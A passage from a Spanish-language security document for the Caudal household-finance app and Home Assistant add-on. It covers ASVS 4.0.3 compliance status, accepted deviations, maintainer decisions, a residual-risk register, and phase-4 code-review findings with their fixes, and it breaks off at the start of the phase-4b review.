| 13.2.1 | Sí | Solo `GET` y `POST` (SPEC §9) | 5 | cumplido (fase 5: solo `GET`/`POST` en `app/api/routing.py`; `tests/api/test_security.py::test_unknown_route_and_method_are_generic`) |
| 13.2.2 | Sí | Validación por esquema pydantic | 5 | cumplido (fase 5: ver 13.1.1) |
| 13.2.3 | Sí | CSRF también en endpoints JSON | 5 | cumplido (fase 5: ver 4.2.2) |
| 13.2.5 | Sí | `Content-Type` comprobado | 5 | cumplido (fase 5: ver 13.1.5) |
| 13.2.6 | Parcial | Integridad por TLS (S) o red interna (I) | 5 | cumplido (fase 5: ver 1.9.1 y 9.2.2) |
| 13.3.x | No | Sin SOAP | — | n/a |
| 13.4.x | No | Sin GraphQL | — | n/a |

### V14 Configuración

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 14.1.1 | Sí | CI reproducible | 1 | cumplido (`uv.lock` con `uv sync --locked`, acciones por SHA de 40 caracteres, herramientas de CI con hash: `.github/tools/requirements-semgrep.txt` y `requirements-zizmor.txt` con `--require-hashes`, binarios con SHA-256 verificado; test `tests/packaging/test_supply_chain.py`) |
| 14.1.2 | No | Sin compilación nativa propia | — | n/a |
| 14.1.3 | Sí | uvicorn/contenedor endurecidos | 5 | cumplido (`app/__main__.py` lanza uvicorn con `proxy_headers=False`, `forwarded_allow_ips=""`, `server_header=False` y sin registro de accesos, `tests/api/test_asvs_pass.py::test_uvicorn_runs_without_proxy_headers_or_server_header`; contenedor endurecido, trabajo `container` del CI y `tests/packaging/test_container.py`) |
| 14.1.4 | Sí | Imagen y add-on desplegables de forma automática | 5 | cumplido (despliegue automático por etiqueta `v*` en `release.yml`, imágenes por digest con Trivy previo al etiquetado y comprobación del add-on en `ci.yml`; tests `tests/packaging/test_release_workflow.py`) |
| 14.2.1 | Sí | pip-audit, Trivy, Renovate | 1 | cumplido (pip-audit y Trivy en `ci.yml`, ambos repetidos cada noche en `nightly.yml`; Dependabot en lugar de Renovate, `.github/dependabot.yml`; test `tests/packaging/test_supply_chain.py`) |
| 14.2.2 | Sí | Sin docs/ejemplos/debug en la imagen; `/docs` y `/openapi.json` de FastAPI desactivados | 5 | cumplido (fase 5: FastAPI sin `/docs`, `/redoc` ni `/openapi.json`, `tests/api/test_matrix.py::test_no_docs_or_openapi`; la imagen solo copia `app` y `docker/`, `tests/packaging/test_container.py`) |
| 14.2.3 | Sí | Sin CDN (si se usara, SRI) | 5 | cumplido (fase 5: `tests/web/test_assets.py::test_no_cdn_and_no_external_url_in_the_frontend`; SRI, 10.3.2) |
| 14.2.4 | Sí | PyPI con hashes; npm solo para verificar hashes vendorizados | 1 | cumplido (`uv sync --locked` con hashes; semgrep y zizmor instalados con `uv pip install --require-hashes` desde `.github/tools/requirements-*.txt` generados con `uv pip compile --generate-hashes`; actionlint, gitleaks, hadolint, trivy y cosign como binarios con SHA-256 comprobado; sin `uvx`; test `tests/packaging/test_supply_chain.py`) |
| 14.2.5 | Sí | SBOM CycloneDX | 5 | cumplido (SBOM CycloneDX de ambas imágenes con `trivy image --format cyclonedx` en `ci.yml`, artefacto `sbom-cyclonedx`, y por plataforma en `release.yml`; test `tests/packaging/test_release_workflow.py::test_ci_scans_both_images_and_keeps_their_sboms`) |
| 14.2.6 | Sí | Lectores en proceso aislado | 3 | cumplido (fase 3/5: ver 1.14.1) |
| 14.3.2 | Sí | `debug=False`, sin `--reload` | 5 | cumplido (fase 5: `FastAPI(debug=False)` y `uvicorn.run` sin `reload`; `tests/api/test_security.py::test_unhandled_errors_are_a_generic_500_with_headers_and_no_detail`) |
| 14.3.3 | Sí | Sin cabecera `Server` ni versiones | 5 | cumplido (uvicorn arranca con `server_header=False`, `tests/api/test_asvs_pass.py::test_uvicorn_runs_without_proxy_headers_or_server_header`, y `EdgeMiddleware` descarta `Server` y `X-Powered-By` de toda respuesta, `tests/api/test_security.py::check_headers`) |
| 14.4.1 | Sí | `Content-Type` con charset | 5 | cumplido (fase 5: `charset=utf-8` en `app/api/edge.py` y estáticos de texto; `tests/api/test_asvs_pass.py::test_text_responses_declare_utf8` (página, página de error y JSON)) |
| 14.4.2 | Sí | `Content-Disposition: attachment` en respuestas de API/exportación que no son para mostrar | 5 | cumplido (fase 6: toda respuesta `application/json` lleva `Content-Disposition: attachment; filename="api.json"` (`app/api/edge.py`); las exportaciones y perfiles ya llevaban `attachment` con nombre generado por el servidor; `tests/api/test_asvs_close.py::test_json_responses_are_attachments_and_pages_are_not`, `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`) |
| 14.4.3 | Sí | CSP (§6.2) | 5 | cumplido (fase 5: `tests/api/test_security.py::test_headers_on_every_get_route_and_identity`, `::test_headers_on_gate_and_error_responses`) |
| 14.4.4 | Sí | `nosniff` | 5 | cumplido (fase 5: mismo test que 14.4.3) |
| 14.4.5 | S | HSTS en `proxy`, `cert` y `self-signed`; no en Ingress (afectaría al origen de HA) ni en `off` (loopback sin TLS) | 5 | cumplido (fase 5: `tests/api/test_tls.py::test_hsts_only_with_own_tls`, `::test_hsts_not_in_off_or_proxy`; con `proxy` lo pone el proxy, desviación de §8.6) |
| 14.4.6 | Sí | `no-referrer` | 5 | cumplido (fase 5: mismo test que 14.4.3) |
| 14.4.7 | Sí | `frame-ancestors` y `X-Frame-Options` por modo | 5 | cumplido (fase 5: `frame-ancestors` y `X-Frame-Options` por modo; mismo test que 14.4.3) |
| 14.5.1 | Sí | Solo `GET`/`POST`; el resto → 405 | 5 | cumplido (fase 5: ver 13.2.1) |
| 14.5.2 | Sí | `Origin` no se usa para autenticar (solo defensa CSRF adicional) | 5 | cumplido (fase 5: `Sec-Fetch-Site` solo como defensa CSRF adicional, `app/api/deps.py`; `tests/api/test_security.py::test_cross_site_post_is_refused_even_with_a_token`) |
| 14.5.3 | Sí | Sin CORS (ningún `Access-Control-Allow-Origin`) | 5 | cumplido (fase 5: sin `CORSMiddleware` ni `Access-Control-*`; `tests/api/test_asvs_pass.py::test_no_cors_headers_even_with_an_origin` (petición con `Origin` y preflight `OPTIONS`)) |
| 14.5.4 | I | **Cabeceras añadidas por el proxy Ingress autenticadas por IP de origen** (ING-S1/S2) | 5 | cumplido (fase 5: `tests/api/test_ingress.py::test_direct_access_is_refused_even_with_forged_headers`, `::test_proxy_without_user_id_or_with_a_bad_one_is_refused`, `tests/api/test_review5_edge.py::test_repeated_identity_headers_are_refused`; manual en HA OS: `docs/addon-checklist.es.md` §4) |

Requisitos eliminados en ASVS 4.0.3 (exactamente 8), que por eso no se listan: 1.4.2, 1.4.3,
1.12.1, 4.1.4, 7.3.2, 13.1.2, 13.2.4 y 14.3.1. Fuente: texto oficial de ASVS 4.0.3 (`OWASP/ASVS`, etiqueta `v4.0.3`: `4.0/en/0x12-V3-Session-management.md`, `4.0/en/0x15-V7-Error-Logging.md` y el CSV `4.0.3-en`), contrastado por el agente `revisor` el 2026-12-19.

### 7.1 Desviaciones aceptadas de ASVS nivel 2 (decisiones del mantenedor del 2026-12-20)

| Req. | Decisión | Alcance | Compensaciones | Riesgo residual |
| --- | --- | --- | --- | --- |
| 6.1.1, 6.1.3 | D-01 (aprobada): sin cifrado de la BD en la aplicación | Ambos modos; incluye descripciones de movimientos y claves de API | Cifrado de disco del anfitrión (FileVault, LUKS, BitLocker) y copias cifradas de HA, recomendados en la documentación de instalación; permisos `0600`/`0700`; contenedor sin root; fichero original no conservado (D-13) | R-01 |
| 8.3.7 (y 6.2.3 n/a) | D-03 (rechazada la exportación cifrada) | Exportación completa CSV/JSON y de perfiles | `POST` + `A+R` (en I, confirmación escrita), aviso previo, `no-store`, `audit_log`, sin secretos en la exportación, límite de frecuencia (LCE-I3) | R-12 |
| 4.3.1 | D-02 (rechazado TOTP): sin MFA para administración | S; en I depende del MFA opcional de HA | AUT-S7: argon2id, retardo exponencial, contraseñas ≥ 12 con lista de comunes, caducidad 30 min/12 h, reautenticación `A+R`, aviso de intentos fallidos, desaconsejar exposición a Internet sin VPN/proxy con autenticación | R-11 |
| Introducción de V2 (nivel 2 ↔ NIST AAL2, multifactor) | D-02 | S | Ídem | R-11. **[V]**: confirmar en el texto oficial de ASVS 4.0.3 si la exigencia de MFA en nivel 2 figura solo en la introducción de V2 o en algún requisito numerado además de 4.3.1; no se cita un número sin comprobarlo |
| 9.2.4 | Sin comprobación de revocación (OCSP/CRL) en las salidas HTTPS a proveedores de precios | Ambos | `httpx`/OpenSSL no la hacen por defecto y añadirla exige un componente propio; solo se envía un ISIN o ticker público (y la clave de API del usuario si el proveedor la exige), sin posiciones ni importes; verificación de certificado y nombre con la raíz de `certifi` (`tests/prices/test_tls_egress.py`); un certificado revocado exigiría además un atacante en la red | R-18 |
| 6.4.1 | Sin gestor de secretos externo | Ambos | `0600`, fuera de SQLite y de exportaciones, campo de solo escritura, secreto de Docker opcional (D-16) | R-15 |

## 8. Riesgos residuales y decisiones abiertas de seguridad

### 8.1 Decisiones de seguridad: resolución (2026-12-20)

| Id | Decisión | Resolución | Consecuencias en este documento |
| --- | --- | --- | --- |
| D-01 | Cifrado de la BD en reposo (ASVS 6.1.1/6.1.3) | **Aprobada (c)**: sin cifrado de aplicación; se apoya en el cifrado de disco del anfitrión y de las copias | Desviación §7.1; R-01; LCE-I2. Revaluar después de 1.0 una frase de paso opcional solo en modo independiente |
| D-02 | MFA (TOTP) para administradores en modo independiente | **Rechazada**: sin MFA | Desviación de 4.3.1 (§7.1); compensaciones AUT-S7; 2.3.2, 2.5.7 y 2.8.x pasan a n/a; R-11 |
| D-03 | Exportaciones cifradas | **Rechazada**: exportaciones en claro | 8.3.7 y 6.2.3 n/a con desviación registrada; compensaciones LCE-I3; R-12 |
| D-04 | Contenedor sin root en el add-on | **Aprobada (a)**: arranque como root solo para `chown` de `/data` y paso a UID 10001 | CON-E1. Verificar en la fase 5 si Supervisor admite sistema de ficheros de solo lectura en el add-on; si no, documentarlo como residual |
| D-05 | MQTT en modo independiente | **Aprobada (a)**: solo add-on y desactivado por defecto | MQT-S1; MQT-I3 añade el conflicto con el nivel `guest` |
| D-06 | TLS | **Resuelta**: en HA, ningún certificado en el add-on (HA o Nabu Casa ponen el TLS; el add-on solo habla con Ingress). En modo independiente, TLS **opcional** con `CAUDAL_TLS` = `off` (solo loopback), `proxy`, `cert` o `self-signed` (SPEC §9.2) | §6.2 (tabla de modos y TLS-S1 a TLS-S3, TLS-I1); AUT-I2; sin modo HTTP para la LAN (D-14) |
| D-07 | Modelo de autorización | **Resuelta**: un hogar con datos compartidos (a); tres niveles `admin`, `viewer`, `guest` («solo portada») en los dos modos; sin `editor` | WEB-E2, WEB-E3, WEB-I4, AUT-E1, ING-E1 |
| D-08 | Fuentes de precio no oficiales | **Aprobada**: permitidas, desactivadas por defecto y con aviso. Ampliada: descarga automática diaria de fondos por ISIN, ETF, ETC y acciones, con proveedores enchufables, algunos con clave de API del usuario | PRE-E1, PRE-E2, PRE-I2, PRE-I3, PRE-S1, PRE-T4, PRE-D2; D-16 y D-19 nuevas |
| D-09 | Perfiles de entidades reales | **Aceptados** en el catálogo comunitario `profiles/community/` (SPEC §6.5); `demo/profiles/` sigue siendo solo inventado. Siguen prohibidos las muestras reales y todo lo derivado de `private/` | §4.12 (COM-*); REP-T1 y REP-I2 actualizados; D-17 y D-21 |
| D-10 | Validación del proxy Ingress | **Adoptada (a)** (sin objeción del mantenedor): IP de par = `172.30.32.2` en código | ING-S1. Verificar el valor contra la documentación vigente de HA al implementar |
| D-11 | Usuarios de HA no administradores | **Resuelta**: Caudal accesible por todo usuario de HA (`panel_admin: false`); administradores iniciales por la opción `admins` (D-15 a); al resto, un `admin` de Caudal les asigna `admin`, `viewer` o `guest`; por defecto `guest`. Caudal autoriza siempre, sin confiar en `panel_admin` | ING-E1, ING-E3, ING-E4, ING-I1, WEB-E2, WEB-E3, WEB-I4; tabla `ha_user`; `setting.ha_allowed_user_ids` deja de ser necesaria; portada en D-20 |
| D-12 | Lectores en proceso aislado | **Adoptada** (recogida en SPEC; sin objeción) | SUB-D3 |
| D-13 | Conservar el fichero original | **Adoptada: no** (DECISIONS: solo SHA-256, nombre saneado y tamaño) | SUB-I1 |

### 8.2 Decisiones nuevas (resueltas por el mantenedor el 2026-12-20)

D-14 y D-15 las respondió expresamente; para D-16 a D-21 indicó seguir la recomendación.

| Id | Decisión | Resolución |
| --- | --- | --- |
| D-14 | ¿Modo HTTP para la LAN en el modo independiente? | **Resuelta (a)**: no existe. `off` solo loopback y, para la red, `proxy`, `cert` o `self-signed` (SPEC §9.2). Sin `CAUDAL_INSECURE_HTTP` ni ninguna otra variante sin `Secure`; cumple `CLAUDE.md` y ASVS sin desviaciones |
| D-15 | Cómo sabe Caudal quién es administrador (Ingress solo envía `X-Remote-User-Id`, `-Name` y `-Display-Name`) | **Resuelta (a)**: administradores iniciales en la opción del add-on `admins` (nombres de usuario de HA, ligados al `X-Remote-User-Id` en su primer acceso; con la lista vacía nadie es `admin` y la portada explica cómo configurarla). Caudal lista en `ha_user` los usuarios de HA que han entrado (`guest` por defecto) y un `admin` asigna el nivel de cada uno, incluida la promoción a `admin`. Los de la opción `admins` no se pueden degradar desde la app; siempre ≥ 1 `admin`; nadie cambia su propio nivel. Descartadas `claim` y `ha_api` (ING-S3, SUP-3 y R-14 no aplican). Amenazas: ING-E1, ING-E3, ING-E4, WEB-E3 |
| D-16 | Almacenamiento de las claves de API de proveedores | **Resuelta (recomendación)**: fichero `/data/provider_keys.json` `0600`, fuera de SQLite (SPEC §7.2) y, en modo independiente, secretos de Docker como alternativa (`/run/secrets/caudal_<proveedor>`, con prioridad y mostrada como «gestionada fuera»). Sin cifrado propio (D-01) |
| D-17 | Distribución de los perfiles comunitarios | **Resuelta (recomendación)**: catálogo de solo lectura en la imagen, añadido uno a uno por un `admin` y `unverified` (SPEC §6.5), con COM-T2 y COM-T3. Nada derivado de `private/`. Desde 1.0.0rc6 (2026-12-25) se admiten los perfiles que aporta el propio mantenedor, con muestras inventadas (COM-I3) |
| D-18 | Minimización de los datos de ingresos y gastos | **Resuelta (recomendación)**: IBAN dentro de contraparte o descripción enmascarado a sus 4 últimos caracteres al importar; longitudes de SPEC (≤ 200 y ≤ 120); `viewer` ve descripciones, `guest` nada; sin retención automática |
| D-19 | Resolución y respaldo entre proveedores | **Resuelta (recomendación)**: `resolve()` solo con el proveedor de mayor prioridad del instrumento; el siguiente solo si no resuelve o a petición del usuario (PRE-I3). SPEC §7.2 debe ajustarse |
| D-20 | Contenido de la portada `guest` | **Resuelta (recomendación)**: la lista de SPEC §9.1 **sin** la fecha de la última importación (WEB-I4) |
| D-21 | Muestras de los perfiles comunitarios | **Resuelta (recomendación)**: solo texto (`.csv`, `.html`, `.txt`), ≤ 64 KiB y ≤ 50 filas; los formatos binarios se versionan como especificación de texto y CI genera el binario (COM-I2). SPEC §6.5 debe ajustarse |

### 8.3 Riesgos residuales

R-01 queda aceptado con D-01 y R-09 con D-06. El resto (R-02 a R-08, R-10 a R-13 y R-15 a R-17)
queda **aceptado según la recomendación por defecto** (indicación del mantenedor del 2026-12-20).
R-14 no aplica (D-15 a).
R-19 a R-26 proceden de la auditoría de seguridad de 2026-12-24 y quedan **aceptados** por el
mantenedor el 2026-12-24, según la recomendación del experto.
R-27 a R-30 y lo añadido de la 1.1 a otras filas proceden de la revisión de cierre del 2026-12-28.

| Id | Riesgo | Motivo de aceptación |
| --- | --- | --- |
| R-01 | Quien tenga acceso al anfitrión, a `/data` o a una copia lee todos los datos, incluidas descripciones y claves de API. La copia cifrada `.caudal` (1.1) queda fuera: la protege su contraseña | Fuera de alcance; D-01 aprobada |
| R-02 | En Ingress, un add-on malicioso con Ingress comparte origen con Caudal y HA | Diseño de HA; mitigado con nonce de CSP y sin datos en almacenamiento del navegador |
| R-03 | Un XSS en Caudal compromete la sesión de HA (mismo origen). Desde la 1.1, quien actúe como administrador puede además llevarse las claves de API, `secret.key`, `pepper.key` y los hashes de contraseña en una copia cifrada con su propia contraseña | Inherente a Ingress; obliga a tratar todo XSS como crítico (incluidos los conceptos de transferencias de terceros, INC-T1) |
| R-04 | Un add-on con `host_network`/`NET_ADMIN` podría falsificar la IP del proxy | Fuera de alcance (compromiso del anfitrión) |
| R-05 | Los proveedores de precios conocen la IP y los instrumentos consultados | Desactivable; solo ISIN/ticker; un proveedor por instrumento (D-19) |
| R-06 | Agregados publicados por MQTT visibles para todo usuario de HA y cliente del broker | Desactivado por defecto, redondeo opcional |
| R-07 | Secretos en memoria no se borran (Python). Incluye la contraseña de la copia y el entorno inicial, que se conserva para reiniciar tras restaurar | ASVS 8.3.6 no viable |
| R-08 | Logs del contenedor sin protección propia contra modificación | Gestionados por HA/Docker |
| R-09 | Tráfico Ingress→app y app→broker sin TLS en la red interna de Supervisor | Red interna aislada; estándar de HA |
| R-10 | Vulnerabilidades desconocidas en `xlrd`/`defusedxml`/parser HTML | Mitigado por proceso aislado con límites de recursos y fuzzing. El proceso lector conserva el mismo usuario, acceso de lectura a `/data` y red: un fallo explotable podría leer la base de datos; reducirlo en la fase 5 (sin red ni `/data` para el hijo si el contenedor lo permite) |
| R-11 | Sin MFA: una contraseña comprometida da acceso completo en modo independiente; en Ingress, `A+R` no puede pedir reautenticación y una sesión de HA robada basta. Desde la 1.1, quien actúe como administrador puede además llevarse las claves de API, `secret.key`, `pepper.key` y los hashes de contraseña en una copia cifrada con su propia contraseña; en Ingress basta la confirmación escrita, y queda `backup.create` en la auditoría | D-02 rechazada; compensaciones AUT-S7 e ING-E3 |
| R-12 | Una exportación completa en claro queda en el equipo del usuario, en descargas sincronizadas con la nube, etc. | D-03 rechazada; compensaciones LCE-I3. Desde la 1.1 hay una copia cifrada para llevarse los datos; la exportación sigue en claro |
| R-13 | Con `CAUDAL_TLS=off` y un mapeo de puertos incorrecto, el servicio queda accesible en la LAN por HTTP (TLS-S1) | Error de despliegue; compose de ejemplo en `127.0.0.1`, aviso en cada arranque, token de `/setup` y retardos de inicio de sesión |
| R-14 | ~~Acceso del add-on a la API de Core~~ | **No aplica (descartada por D-15 a)** |
| R-15 | Claves de API de proveedores en `/data` sin cifrar. Desde la 1.1 también viajan en la copia cifrada | D-01 y D-16; el usuario usa claves dedicadas con permisos mínimos |
| R-16 | Un perfil comunitario aceptado por un `admin` sin revisarlo bien falsea cifras | `unverified` por defecto, vista previa, coherencia de saldos y conciliación |
| R-17 | Con MQTT activo, los usuarios `guest` ven en HA los agregados (y los sensores de ahorro, si se activan) que Caudal les oculta | Aviso explícito al activar MQTT y cada sensor (MQT-I3) |
| R-18 | Sin comprobación de revocación de certificados (ASVS 9.2.4) en las salidas a proveedores: un certificado revocado pero todavía válido se aceptaría | Solo viaja un ISIN o ticker público; haría falta además un atacante en la ruta de red; desviación aceptada en §7.1 (aprobada por el mantenedor, 2026-12-21) |
| R-19 | El proceso lector aislado limita recursos, pero no es una barrera de confidencialidad: con el mismo usuario puede leer los secretos de `/data` (`secret.key`, claves de API, base de datos) y, en Linux, el entorno inicial del proceso principal (`/proc/<pid>/environ`). Vale también para el proceso que examina una copia recibida (§4.14) | Recomendación de la auditoría (D-12 y SUP-2): separarlo exige otro usuario o espacio de nombres por lectura; el entorno del proceso ya no contiene secretos tras el arranque. Revisar `xlrd` (R-10) |
| R-20 | En Ingress, `X-Ingress-Path` se comprueba solo por su forma: un proxy de HA comprometido podría apuntar los enlaces de Caudal a otro add-on | Solo el proxy de Supervisor llega a la aplicación y él fija la cabecera; su compromiso está fuera de alcance (§2) |
| R-21 | Las cachés en memoria (resumen, flujo de caja, conciliación, comprobación, previsión, lista de intereses) no ven lo que escribe otro proceso (la línea de comandos): pueden mostrar cifras anteriores hasta la siguiente escritura de datos de la aplicación o un reinicio. Sus objetos se comparten entre peticiones e hilos (la lista de intereses es de solo lectura; el libro, el calculador y los informes no lo son en el lenguaje). La 1.1 añade las de presupuesto, gastos que se repiten, contrapartes y carteras, y MQTT comparte el cálculo del Resumen | Sin efecto sobre confidencialidad (todo `viewer` ve lo mismo) ni sobre los datos guardados; quien los recibe solo los lee. Del ajuste `setting` solo se exime una sentencia de una clave. Las escrituras y rutas de acceso, sesiones y auditoría no vacían las cachés (un anónimo no puede forzar recálculos con accesos fallidos) |
| R-22 | Dos usuarios `viewer` de acuerdo pueden ocupar las dos plazas de exportación y dejar sin exportar al resto (cada uno tiene una plaza como máximo, con una pausa entre exportaciones) | Son miembros autenticados del hogar, solo afecta a las exportaciones y queda registrado (`list.export`) |
| R-23 | Nombres confundibles entre alfabetos (por ejemplo una letra cirílica que parece latina) y, en los nombres que teclea un administrador (entidades, titulares, cuentas, instrumentos, categorías), caracteres que algunas fuentes dibujan en blanco: dos nombres pueden leerse igual | Un catálogo de caracteres confundibles es desproporcionado para un hogar y solo un `admin` teclea esos nombres, sin efecto en la autorización. Los nombres de usuario de HA sí se limitan a una lista de caracteres permitidos; el nivel se liga a la clave exacta del nombre y las concesiones pueden hacerse por el id de 32 caracteres |
| R-24 | Los textos de movimientos importados conservan los caracteres de dirección (decisión de importación) y los tecleados pueden llevar caracteres invisibles | En pantalla van aislados (`<bdi>`) y marcados con su código; las exportaciones van protegidas contra fórmulas |
| R-25 | En Ingress no se comprueba `Origin` en las peticiones que modifican (WEB-S1) | Caudal no conoce el origen de Home Assistant; no hay formularios anónimos, el token CSRF va ligado al usuario y `Sec-Fetch-Site` se comprueba cuando está presente |
| R-26 | Un usuario de HA con un nombre parecido (H-1) que quedó como administrador fijado en dev14 conserva ese vínculo tras actualizar; después no se distingue del legítimo | Requiere un usuario de HA creado por un administrador de HA; la fila del usuario real aparece marcada como conflicto en «Usuarios y niveles», y la nota de la versión pide revisarla tras actualizar |
| R-27 | Una copia `.caudal` preparada por quien conoce su contraseña puede traer cifras falsas, otros usuarios o claves conocidas (1.1) | Es lo que significa restaurarla; solo un administrador, en una instalación vacía y viendo antes quién administrará (§4.14) |
| R-28 | Quien consigue un `.caudal` prueba contraseñas sin límite fuera de Caudal, y si se pierde la contraseña la copia no se abre (1.1) | Argon2id con 64 MiB y 12 caracteres como mínimo; una puerta de recuperación serviría también al atacante |
| R-29 | Lo que se teclea en los filtros de movimientos y contrapartes (textos y, desde la 1.1, importes) queda en el historial del navegador y en los registros de un proxy del usuario | Lo escribe el propio usuario; permite volver atrás y guardar la búsqueda. Caudal no lo registra y `Referrer-Policy: no-referrer` impide que salga |
| R-30 | Informes de carteras de 500 posiciones con compra mínima: decenas de peticiones a la vez hacen esperar a las demás (1.1, SUB-D10) | Solo miembros autenticados del hogar, con un tope por cálculo |

### 8.4 Revisión de la fase 4: posiciones y conciliación (2026-12-20)

Alcance: `17aea51..1682284` (`app/imports/reconciliation.py`, `anticipate.py`, cambios en
`service.py`, `assemble.py`, `batch.py`, `types.py`, `app/db/repository.py`, `app/db/audit.py`,
generador de la demo y tests). Herramientas: bandit (`app`, `scripts`) y ruff (reglas S) sin
hallazgos; semgrep con `.semgrep` y los conjuntos del registro sobre el código de `app` cambiado sin
hallazgos; gitleaks sobre el rango sin fugas; pip-audit y Trivy no aplican (sin cambios de
dependencias ni de contenedor).

Correcto: las tres escrituras (`adjust`, `review`, `use_as_opening`) llaman a `require_admin` antes
de abrir la transacción; un rechazo no escribe nada; la auditoría guarda solo ids y recuentos; los
logs, solo ids y recuentos; SQL solo con el ORM; `Decimal` en todo el código; `anticipate` solo lee.
La marca `W_OPENING_COST_ESTIMATED` en `external_id` no se puede falsificar desde un fichero
(`estimated_cost_movements` filtra por `origin = 'reconciliation'`). **Sustituida por 0004** (la marca es la columna `cost_estimated`). Una instantánea de un lote
revertido se borra explícitamente y después da `E_SNAPSHOT_NOT_FOUND`. Los datos de la demo son
generados y los perfiles nuevos tienen nombres inventados (no se ha comparado con `private/`, por
norma).

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F4-A1 | Alta | Condición de carrera (TOCTOU) en `use_as_opening` y `adjust`: pysqlite no abre la transacción hasta el primer DML, así que las comprobaciones (`E_OPENING_EXISTS`, `E_NOTHING_TO_ADJUST`) se leen fuera de la transacción de escritura. Dos peticiones simultáneas (doble clic, dos pestañas) duplican la apertura (20 de 20 intentos) o el ajuste (4 de 5). La causa está en `app/db/engine.py` y afecta a todos los servicios que comprueban y luego escriben | Corregido: `BEGIN IMMEDIATE` en el motor; test de dos hilos |
| F4-M1 | Media | `use_as_opening` no tiene en cuenta los movimientos anteriores de las cuentas que liquidan en la cuenta (`settlement_account_id`): permite la apertura y la caja se cuenta dos veces | Corregido: incluye las cuentas que liquidan en ella |
| F4-M2 | Media | Los movimientos de ajuste y de apertura sobreviven a la reversión del lote cuya instantánea los originó, sin ningún vínculo con ese lote | Corregido: migración 0004, `E_BATCH_HAS_RECONCILIATION` |
| F4-B1 | Baja | Un coste o un valor negativos declarados en una línea de instrumento provocan `IntegrityError` (CHECK `cost_override_nonneg`) en lugar de un código cerrado | Corregido: `E_SIGN` en el lector y en `_from_rows` |
| F4-B2 | Baja | Las marcas de apertura (`description`) y de coste estimado (`external_id`) son texto que el administrador puede editar: si se edita, se desactiva `E_OPENING_EXISTS` o se cambia el aviso | Corregido: columnas `reconciliation_kind` y `cost_estimated`, índice único de apertura |
| F4-B3 | Baja | Coste cuadrático en `_from_rows` y sin límite de instrumentos nuevos por lote; `overview` carga un libro por cuenta | Corregido: índice por diccionario y límite de 5 000 líneas (`overview` queda como estaba, aceptado) |
| F4-B4 | Baja | Si se ejecuta `adjust` y después `use_as_opening` sobre la misma instantánea de una cuenta vacía, las posiciones se duplican (los ajustes del mismo día no bloquean la apertura) | Corregido: un `adjust` de fecha ≤ `as_of` bloquea la apertura |
| F4-B5 | Baja | Desempate del último saldo entre una fila `ignore` (divisa "") y una de caja de la misma fecha según el orden del diccionario, no según la posición de la fila; reimportar un extracto idéntico no crea instantánea, así que revertir el primer lote la borra | Corregido: desempate por posición y una instantánea por lote |

Para la fase 5: `report`, `overview` y `estimated_cost_movements` no reciben `actor`. Las rutas
deben exigir `viewer` o superior y negar `guest` antes de cargar la instantánea (WEB-I4).

**Segunda revisión (2026-12-20, commit `c35a085`, rango `17aea51..c35a085`).** Herramientas:
bandit (`-c pyproject.toml -r app scripts`) y ruff (reglas S) sin hallazgos; semgrep 1.190.0 como
en CI (tests de reglas en verde y escaneo de `app` y `.github` con `.semgrep` y los conjuntos del
registro: 0 hallazgos); gitleaks sobre el rango sin fugas. Verificado:

- F4-A1: `BEGIN IMMEDIATE` en toda sesión abierta con `factory.begin()`; ninguna sesión de
  escritura contiene `await`, red ni el lector aislado (barrido del AST). Repetidos los scripts de
  la primera revisión: 0 duplicados en 5 carreras de `adjust`, 0 en 15 carreras de tres
  `use_as_opening` y un `adjust` simultáneos.
- F4-M1: con una cuenta que liquida en la cuenta y movimientos anteriores, la apertura da
  `E_OPENING_EARLIER_MOVEMENTS`.
- F4-M2: `rollback` comprueba `E_BATCH_HAS_RECONCILIATION` dentro de la transacción de escritura;
  `ON DELETE RESTRICT` como segunda barrera. Ninguna otra ruta borra instantáneas ni lotes (las
  cuentas no se borran en cascada).
- F4-B1: un coste o valor negativos dan `E_SIGN` en el lector y en `use_as_opening`.
- F4-B2: columnas `reconciliation_kind`, `reconciliation_snapshot_id` y `cost_estimated` con
  CHECK; índice parcial `ux_movement_opening`; `ManualMovements.update` bloquea cuenta, fecha, tipo
  e instrumento (`E_RECONCILIATION_LOCKED`).
- F4-B3, F4-B4 y F4-B5 corregidos según la tabla.
- Confirmación de un extracto solo con saldo: la instantánea solo va a la cuenta elegida en la
  vista previa, a un alias que ya creó un `admin` o a la cuenta que el `admin` asigna a una
  referencia sin resolver (que ahora se pregunta y bloquea la confirmación); todo exige `admin` y
  se ve en la vista previa. No permite escribir instantáneas en cuentas no elegidas.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F4-B6 | Baja | `ManualMovements.update` no bloquea `currency` en un movimiento de conciliación: cambiar la divisa de una línea de apertura a otra que ya tiene apertura en la cuenta choca con `ux_movement_opening` y sale un `IntegrityError` sin capturar (error 500 en la fase 5) en lugar de un código cerrado (`app/imports/manual.py:418-424`) | Abierto: añadir `currency` a la comprobación de `E_RECONCILIATION_LOCKED` o traducir el `IntegrityError` |
| F4-I1 | Info | La migración 0004 crea `ux_movement_opening` antes de rellenar `reconciliation_kind`; una base con aperturas duplicadas (la carrera de F4-A1) haría fallar la actualización y el arranque. Las filas antiguas tampoco reciben `reconciliation_snapshot_id`, así que F4-M2 no las protege. No se puede dar con datos reales: ninguna versión publicada (`main`) escribe movimientos de conciliación | Aceptado |
| F4-I2 | Info | Sin `_stored_equal`, ni detección de fichero repetido, reimportar el mismo extracto ya no queda «vacío»: se confirma otro lote solo con su instantánea de saldo. No falsea cifras (cuenta la última), pero el historial de lotes puede crecer | Aceptado |

Sin hallazgos críticos ni altos: la fase 4 no queda bloqueada por seguridad.

### 8.5 Revisión de la fase 4b: ingresos, gastos y ahorro (2026-12-20)

Alcance: `1c9018e..d19313a` (migración 0005, `app/db/category_catalog.py`, `app/core/categorize.py`,
`app/core/textnorm.py`, `app/core/calc/cashflow.py`, cambio del motor en `app/core/calc/engine.py`,
`app/imports/categories.py` y `cashflow.py` (hoy `app/cashflow/categories.py` y `app/cashflow/service.py`),
`categorize_rows.py`, cambios en `service.py`, demo de
tarjeta de crédito y reglas). Herramientas: bandit (`-c pyproject.toml -r app scripts`) y ruff (reglas
S) sin hallazgos; semgrep 1.190.0 como en CI (tests de reglas y escaneo de `app` y `.github` con
`.semgrep` y los conjuntos del registro): 0 hallazgos; gitleaks sobre el rango sin fugas; pip-audit y
Trivy no aplican (sin cambios de dependencias ni de contenedor). Tests de la fase (131) y de
migraciones en verde.

Correcto:

